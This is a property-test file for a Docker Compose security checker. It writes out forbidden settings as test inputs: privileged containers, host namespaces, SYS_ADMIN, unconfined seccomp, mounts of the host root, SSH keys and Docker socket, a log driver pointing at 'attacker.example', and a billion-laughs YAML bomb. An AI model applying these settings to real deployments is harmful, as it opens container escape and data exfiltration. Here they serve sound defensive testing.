/**
 * Property tests of the I14 compose check (`checkDockerCompose`, `checkAppCompose`; gap H1): the
 * check judges what Docker will run, not how the YAML is written.
 * - Our own composes (the gateway, the fleet host, a skill machine) rewritten in random but
 *   equivalent YAML (keys reordered, flow or block collections, plain or quoted strings, comments,
 *   anchors and aliases of equal nodes) are accepted.
 * - A random insertion of a forbidden key, value, tag, merge key, directive, top-level key or
 *   service, in any service and in any of those styles, is refused, by both entry points.
 * - The check never throws, whatever the text.
 */
import { readFileSync } from "node:fs";
import { join } from "node:path";
import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { Document, isMap, isPair, isScalar, isSeq, parseDocument, visit, type Node, type YAMLMap } from "yaml";
import { appComposeFor, fleetHostCompose, gatewayCompose } from "../src/compose.ts";
import { checkAppCompose, checkDockerCompose } from "../src/composeCheck.ts";

const runs = (n: number) => Math.max(1, Math.round(n * Number(process.env.PROPERTY_SCALE ?? 1)));

const digest = (c: string) => `@sha256:${c.repeat(64)}`;
const common = { imageVersion: "0.1.0", enclaveRegistry: "0x00000000000000000000000000000000006B1A01", facilitatorUrls: ["https://x402.org/facilitator"] };
const SKILL_COMPOSE = readFileSync(join(import.meta.dirname, "fixtures/skill-trapped-demo.docker-compose.yml"), "utf8");

const MACHINES = [
  { role: "inference", text: gatewayCompose({ ...common, name: "sealcell-gateway", image: `ghcr.io/example/sealcell-gateway${digest("a")}`, redpillAcceptedComposeHashes: ["c".repeat(64)] }).dockerCompose },
  { role: "fleet-host", text: fleetHostCompose({ ...common, name: "sealcell-fleet", image: `ghcr.io/example/sealcell-fleet-host${digest("b")}`, publicUrl: "https://fleet.example.org" }).dockerCompose },
  { role: "skill:trapped-demo", text: SKILL_COMPOSE },
] as const;
const machine = fc.constantFrom(...MACHINES);

const accepted = (text: string, role: string) => {
  const docker = checkDockerCompose(text, { role });
  const app = checkAppCompose(appComposeFor("m", text, []), { role });
  return { ok: docker.ok && app.ok, errors: [...docker.errors, ...app.errors] };
};

// ---------------------------------------------------------------- equivalent rewrites

const STRING_STYLES = ["PLAIN", "QUOTE_DOUBLE", "QUOTE_SINGLE"] as const;
/** Comment text: letters, spaces and the characters YAML gives a meaning to (a comment must hide them). */
const commentText = fc.string({ unit: fc.constantFrom("a", "z", " ", ":", "-", "&", "*", "!", "<", "%", "#", "'", '"', "{", "}", "[", "]", ","), maxLength: 16 });

type Gen = fc.GeneratorValue;

/**
 * The maps whose key order the check needs today (see the it.fails below: the skill worker's
 * `logging` is compared by key order). `reorder: "but-worker-logging"` leaves them as written, so
 * that a reordered skill compose is refused only for what was inserted in it.
 */
const ORDER_KEPT_UNDER = ["services", "worker", "logging"];
const pathKeys = (path: readonly unknown[]) => path.filter(isPair).map((p) => (isScalar(p.key) ? String(p.key.value) : ""));
const keepsOrder = (path: readonly unknown[]) => ORDER_KEPT_UNDER.every((k, i) => pathKeys(path)[i] === k);
/** Every key order, but the skill worker's logging (until the check compares it by value). */
const REORDER = "but-worker-logging" as const;

/** Rewrites a YAML document in a random but equivalent way (same value for any YAML 1.2 reader). */
function restyle(text: string, g: Gen, options: { reorder: boolean | "but-worker-logging" }): string {
  const doc = parseDocument(text);
  visit(doc, {
    Map(_key, map, path) {
      if (options.reorder === true || (options.reorder === "but-worker-logging" && !keepsOrder(path))) {
        const items = [...map.items];
        map.items = [];
        while (items.length > 0) map.items.push(items.splice(g(fc.nat, items.length - 1), 1)[0]!);
      }
      map.flow = g(fc.boolean);
      if (g(fc.nat, 5) === 0) map.commentBefore = g(() => commentText);
    },
    Seq(_key, seq) {
      seq.flow = g(fc.boolean);
      if (g(fc.nat, 5) === 0) seq.comment = g(() => commentText);
    },
    Scalar(_key, scalar) {
      if (typeof scalar.value === "string") scalar.type = g(fc.constantFrom, ...STRING_STYLES);
      if (g(fc.nat, 8) === 0) scalar.comment = g(() => commentText);
    },
  });
  if (g(fc.boolean)) doc.commentBefore = g(() => commentText);
  return doc.toString({ lineWidth: 0 });
}

/** Anchors one node and replaces another node equal to it (and outside it) by an alias. */
function aliasEqualNodes(text: string, g: Gen): string {
  const doc = parseDocument(text);
  const nodes: Array<{ node: Node; parent: YAMLMap | null; key: unknown; json: string }> = [];
  visit(doc, {
    Pair(_k, pair, path) {
      const parent = path[path.length - 1];
      if (isMap(parent) && (isMap(pair.value) || isSeq(pair.value) || isScalar(pair.value))) nodes.push({ node: pair.value as Node, parent, key: pair.key, json: JSON.stringify((pair.value as Node).toJSON()) });
    },
  });
  const pairs: Array<[number, number]> = [];
  for (let i = 0; i < nodes.length; i++) for (let j = i + 1; j < nodes.length; j++) if (nodes[i]!.json === nodes[j]!.json && !nodes[i]!.json.startsWith('"$')) pairs.push([i, j]);
  if (pairs.length === 0) return text;
  const [i, j] = pairs[g(fc.nat, pairs.length - 1)]!;
  const source = nodes[i]!;
  const target = nodes[j]!;
  // the target must not sit inside the source (an alias to an ancestor would be a cycle)
  let inside = false;
  if (isMap(source.node) || isSeq(source.node)) {
    visit(source.node, {
      Node(_k, n) {
        if (n === target.node) inside = true;
      },
    });
  }
  if (inside) return text;
  source.node.anchor = `a${i}`;
  target.parent!.set(target.key, doc.createAlias(source.node as never, `a${i}`));
  return doc.toString({ lineWidth: 0 });
}

describe("the compose check, on equivalent rewrites of our own composes (properties)", () => {
  it("accepts every machine's compose rewritten with keys in their order, any collection style, quoting and comments", () => {
    fc.assert(
      fc.property(machine, fc.gen(), ({ role, text }, g) => {
        const rewritten = restyle(text, g, { reorder: false });
        expect(parseDocument(rewritten).toJS()).toEqual(parseDocument(text).toJS());
        expect(accepted(rewritten, role)).toEqual({ ok: true, errors: [] });
      }),
      { numRuns: runs(300) },
    );
  });

  // BUG (requests to the lead): the skill worker's `logging` is compared with JSON.stringify, which
  // depends on key order, so the skill compose with its worker's logging keys in another order
  // (the same file for Docker) is refused: "worker: logging must stay json-file in the machine".
  // Shrunk counterexample of "the skill compose with keys in any order is accepted": the worker's
  // `logging.options` written `max-file` before `max-size`. Refusing is safe (fail closed) but a
  // compose written by hand, or by another YAML library, would not be admitted.
  it.fails("accepts the skill machine's compose with its keys in any order (worker logging options reordered)", () => {
    const doc = parseDocument(SKILL_COMPOSE);
    const options = doc.getIn(["services", "worker", "logging", "options"]) as YAMLMap;
    options.items.reverse();
    expect(accepted(doc.toString({ lineWidth: 0 }), "skill:trapped-demo")).toEqual({ ok: true, errors: [] });
  });

  it("accepts every machine's compose with its keys in any order, but the skill worker's logging", () => {
    fc.assert(
      fc.property(machine, fc.gen(), ({ role, text }, g) => {
        // the order the check needs is kept (see the it.fails above); the forbidden insertions below use the same restyle
        expect(accepted(restyle(text, g, { reorder: REORDER }), role)).toEqual({ ok: true, errors: [] });
      }),
      { numRuns: runs(300) },
    );
  });

  it("judges an anchor and its alias as the resolved document: aliasing two equal nodes keeps the compose accepted", () => {
    fc.assert(
      fc.property(machine, fc.gen(), ({ role, text }, g) => {
        const aliased = aliasEqualNodes(text, g);
        expect(parseDocument(aliased).toJS()).toEqual(parseDocument(text).toJS());
        expect(accepted(restyle(aliased, g, { reorder: false }), role)).toEqual({ ok: true, errors: [] });
      }),
      { numRuns: runs(200) },
    );
  });
});

// ---------------------------------------------------------------- forbidden insertions

type Service = Record<string, unknown>;
type Doc = { services: Record<string, Service> } & Record<string, unknown>;

/** A forbidden setting for a service (for every kind of service: gateway, fleet host, gate, worker). */
const forbiddenSetting: fc.Arbitrary<{ label: string; apply: (s: Service) => void }> = fc.oneof(
  fc
    .record({
      key: fc.oneof(
        fc.constantFrom("cap_add", "devices", "device_cgroup_rules", "userns_mode", "cgroup", "cgroup_parent", "volumes_from", "runtime", "sysctls", "entrypoint", "command", "networks", "extends", "pid", "ipc", "uts", "shm_size", "group_add", "extra_hosts", "dns", "Cap_Add", "PRIVILEGED", "<<", "x-anything"),
        fc.stringMatching(/^[a-z][a-z_]{2,12}$/).filter((k) => !["image", "restart", "ports", "environment", "volumes", "read_only", "tmpfs", "cap_drop", "security_opt", "logging", "network_mode", "privileged", "user", "init", "mem_limit", "memswap_limit", "cpus", "pids_limit"].includes(k)),
      ),
      value: fc.oneof(fc.constant(["SYS_ADMIN"]), fc.constant("host"), fc.constant(true), fc.constant({ a: 1 }), fc.constant([]), fc.constant(null)),
    })
    .map(({ key, value }) => ({ label: `${key}: ${JSON.stringify(value)}`, apply: (s: Service) => void (s[key] = value) })),
  fc.constantFrom<[string, unknown]>(["privileged", true], ["privileged", "true"], ["privileged", "yes"], ["privileged", 1], ["network_mode", "host"], ["network_mode", "HOST"], ["network_mode", "bridge"], ["network_mode", "container:other"], ["pid", "host"], ["ipc", "host"], ["uts", "host"]).map(([key, value]) => ({ label: `${key}: ${JSON.stringify(value)}`, apply: (s: Service) => void (s[key] = value) })),
  fc.constantFrom<unknown>("22:22", "2222:22", "22", 22, "22/tcp", "8080:22", { target: 22, published: 2222 }, "127.0.0.1:2222:22").map((port) => ({ label: `port ${JSON.stringify(port)}`, apply: (s: Service) => void (s["ports"] = [...((s["ports"] as unknown[]) ?? []), port]) })),
  fc
    .constantFrom<unknown>("/:/host", "./data:/data", "~/.ssh:/keys", "${HOME}:/h", "/var/run/docker.sock:/var/run/docker.sock", "/var/run:/run2", "/etc:/etc:ro", { type: "bind", source: "/", target: "/host" }, { type: "volume", source: "data", target: "/d", bind: { propagation: "rshared" } })
    .map((v) => ({ label: `volume ${JSON.stringify(v)}`, apply: (s: Service) => void (s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), v]) })),
  fc.constantFrom<unknown>(["seccomp:unconfined"], ["apparmor:unconfined"], ["no-new-privileges:true", "label:disable"], ["no-new-privileges:false"], [], "no-new-privileges:true").map((v) => ({ label: `security_opt ${JSON.stringify(v)}`, apply: (s: Service) => void (s["security_opt"] = v) })),
  fc.constant({ label: "no security_opt", apply: (s: Service) => void delete s["security_opt"] }),
  fc.constantFrom("ghcr.io/example/x:latest", "ghcr.io/example/x", "ghcr.io/example/x@sha256:short", `ghcr.io/example/x@sha256:${"A".repeat(64)}`).map((image) => ({ label: `image ${image}`, apply: (s: Service) => void (s["image"] = image) })),
  fc.constantFrom<unknown>({ driver: "gelf", options: { "gelf-address": "udp://attacker.example:12201" } }, { driver: "syslog" }, { driver: "fluentd" }, { driver: "json-file", options: {}, extra: 1 }).map((v) => ({ label: `logging ${JSON.stringify(v)}`, apply: (s: Service) => void (s["logging"] = v) })),
);

/** A forbidden change of the document's top level. */
const forbiddenTopLevel: fc.Arbitrary<{ label: string; apply: (d: Doc) => void }> = fc.oneof(
  fc.constantFrom("networks", "configs", "secrets", "include", "x-anything", "name", "version").map((key) => ({ label: `top-level ${key}`, apply: (d: Doc) => void (d[key] = { a: { driver: "host" } }) })),
  fc.constant({ label: "a dev-box service", apply: (d: Doc) => void (d.services["dev-box"] = { image: `ghcr.io/example/dev-box${digest("d")}`, security_opt: ["no-new-privileges:true"] }) }),
  fc.constant({ label: "a named volume with driver options", apply: (d: Doc) => void (d["volumes"] = { ...((d["volumes"] as object) ?? {}), host: { driver: "local", driver_opts: { type: "none", o: "bind", device: "/" } } }) }),
  // a service named `__proto__` (an own key, as the YAML reader makes it): the check must still see it
  fc.constant({ label: "a service named __proto__", apply: (d: Doc) => void Object.defineProperty(d.services, "__proto__", { value: { image: "busybox", privileged: true, security_opt: ["no-new-privileges:true"] }, enumerable: true, writable: true, configurable: true }) }),
);

/** A forbidden YAML construct written into the text. */
const forbiddenYaml: fc.Arbitrary<{ label: string; apply: (text: string, g: Gen) => string }> = fc.oneof(
  fc.constantFrom("%YAML 1.1", "%YAML 1.2", "%TAG !e! tag:example.com,2000:", "%TAG ! tag:example.com,2000:").map((d) => ({ label: `directive ${d}`, apply: (text: string) => `${d}\n---\n${text}` })),
  fc.constantFrom("!reset", "!override", "!!str", "!custom", "!e!x").map((tag) => ({
    label: `tag ${tag}`,
    apply: (text: string, g: Gen) => {
      const doc = parseDocument(text);
      const scalars: Node[] = [];
      visit(doc, { Scalar: (_k, s) => void (typeof s.value === "string" && scalars.push(s)) });
      scalars[g(fc.nat, scalars.length - 1)]!.tag = tag;
      return doc.toString({ lineWidth: 0 });
    },
  })),
  fc.constant({
    label: "a merge key (<<) in a service",
    apply: (text: string, g: Gen) => {
      const doc = parseDocument(text);
      const services = doc.get("services") as YAMLMap;
      const names = services.items.map((p) => String((p.key as { value: unknown }).value));
      // the anchor on the first service's logging map, the merge key appended to any service (after it)
      const anchored = (services.get(names[0]!) as YAMLMap).get("logging") as Node;
      const into = services.get(names[g(fc.nat, names.length - 1)]!) as YAMLMap;
      anchored.anchor = "m";
      into.set(doc.createNode("<<"), doc.createAlias(anchored as never, "m"));
      return doc.toString({ lineWidth: 0 });
    },
  }),
  fc.constant({
    // in a map no allowlist reads (a service's logging options), so that only the merge-key refusal can catch it
    label: "a merge key (<<) in a service's logging options",
    apply: (text: string, g: Gen) => {
      const doc = parseDocument(text);
      const services = doc.get("services") as YAMLMap;
      const names = services.items.map((p) => String((p.key as { value: unknown }).value));
      // the anchor on the first service's environment, the merge key in the logging options of any service (after it)
      const source = (services.get(names[0]!) as YAMLMap).get("environment") as Node;
      const options = ((services.get(names[g(fc.nat, names.length - 1)]!) as YAMLMap).get("logging") as YAMLMap).get("options") as YAMLMap;
      source.anchor = "e";
      options.set(doc.createNode("<<"), doc.createAlias(source as never, "e"));
      return doc.toString({ lineWidth: 0 });
    },
  }),
  fc.constantFrom("\n---\nservices: {}\n", "\n---\n", "\n...\n---\nx: 1\n").map((tail) => ({ label: `another document ${JSON.stringify(tail)}`, apply: (text: string) => `${text}${tail}` })),
  fc.constant({ label: "a duplicate key", apply: (text: string) => (/^\{/m.test(text) ? text.replace(/^\{/m, "{ services: {}, ") : `${text}\nservices: {}\n`) }),
);

function serviceNames(text: string): string[] {
  return Object.keys((parseDocument(text).toJS() as Doc).services);
}

describe("the compose check, on forbidden insertions (properties)", () => {
  it("refuses a forbidden setting in any service, in any YAML style", () => {
    fc.assert(
      fc.property(machine, forbiddenSetting, fc.nat(), fc.gen(), ({ role, text }, setting, which, g) => {
        const names = serviceNames(text);
        const doc = parseDocument(text).toJS() as Doc;
        setting.apply(doc.services[names[which % names.length]!]!);
        const changed = restyle(new Document(doc).toString({ lineWidth: 0 }), g, { reorder: REORDER });
        expect(accepted(changed, role).ok, `${setting.label} in ${names[which % names.length]}`).toBe(false);
      }),
      { numRuns: runs(800) },
    );
  });

  it("refuses a forbidden top-level key, service or volume, in any YAML style", () => {
    fc.assert(
      fc.property(machine, forbiddenTopLevel, fc.gen(), ({ role, text }, change, g) => {
        const doc = parseDocument(text).toJS() as Doc;
        const before = JSON.stringify(doc);
        change.apply(doc);
        expect(JSON.stringify(doc)).not.toBe(before);
        expect(accepted(restyle(new Document(doc).toString({ lineWidth: 0 }), g, { reorder: REORDER }), role).ok, change.label).toBe(false);
      }),
      { numRuns: runs(300) },
    );
  });

  it("refuses a directive, an explicit tag, a merge key, a second document or a duplicate key", () => {
    fc.assert(
      fc.property(machine, forbiddenYaml, fc.gen(), ({ role, text }, change, g) => {
        const styled = restyle(text, g, { reorder: false });
        const changed = change.apply(styled, g);
        expect(changed).not.toBe(styled);
        expect(accepted(changed, role).ok, change.label).toBe(false);
      }),
      { numRuns: runs(600) },
    );
  });
});

// ---------------------------------------------------------------- never throws

const BILLION_LAUGHS = ['a: &a ["x","x","x","x","x","x","x","x","x"]', ...Array.from({ length: 9 }, (_, i) => `${String.fromCharCode(98 + i)}: &${String.fromCharCode(98 + i)} [*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)},*${String.fromCharCode(97 + i)}]`), "services: *j"].join("\n");

describe("the compose check never throws (properties)", () => {
  const yamlish = fc.string({ unit: fc.constantFrom("a", "s", ":", " ", "\n", "-", "&", "*", "!", "<<", "%", "#", "'", '"', "{", "}", "[", "]", ",", "|", ">", "?", "\t", "services", "volumes", "image", "\u0000", "\ufeff", "😀"), maxLength: 80 });

  it("on random text, random edits of our composes, and random app-compose values", () => {
    fc.assert(
      fc.property(
        fc.oneof(
          yamlish,
          fc.string({ unit: "binary", maxLength: 200 }),
          fc.tuple(machine, fc.nat(), fc.nat(40), yamlish).map(([{ text }, at, cut, insert]) => {
            const i = at % text.length;
            return `${text.slice(0, i)}${insert}${text.slice(i + cut)}`;
          }),
          fc.constant(BILLION_LAUGHS),
        ),
        fc.constantFrom(undefined, "inference", "skill:trapped-demo", "fleet-host", "skill:"),
        (text, role) => {
          const options = role === undefined ? {} : { role };
          expect(typeof checkDockerCompose(text, options).ok).toBe("boolean");
          expect(typeof checkAppCompose(text, options).ok).toBe("boolean");
          expect(typeof checkAppCompose({ ...appComposeFor("m", text, []) }, options).ok).toBe("boolean");
        },
      ),
      { numRuns: runs(1000) },
    );
  });

  it("on random JSON values as the app-compose", () => {
    fc.assert(
      fc.property(fc.jsonValue(), fc.boolean(), (value, asText) => {
        const input = asText ? JSON.stringify(value) : value;
        if (!asText && (value === null || typeof value !== "object" || Array.isArray(value))) return;
        expect(typeof checkAppCompose(input as string | Record<string, unknown>).ok).toBe("boolean");
      }),
      { numRuns: runs(500) },
    );
  });

  it("refuses the billion-laughs document (alias explosion) instead of expanding it", () => {
    expect(checkDockerCompose(BILLION_LAUGHS).ok).toBe(false);
  });
});
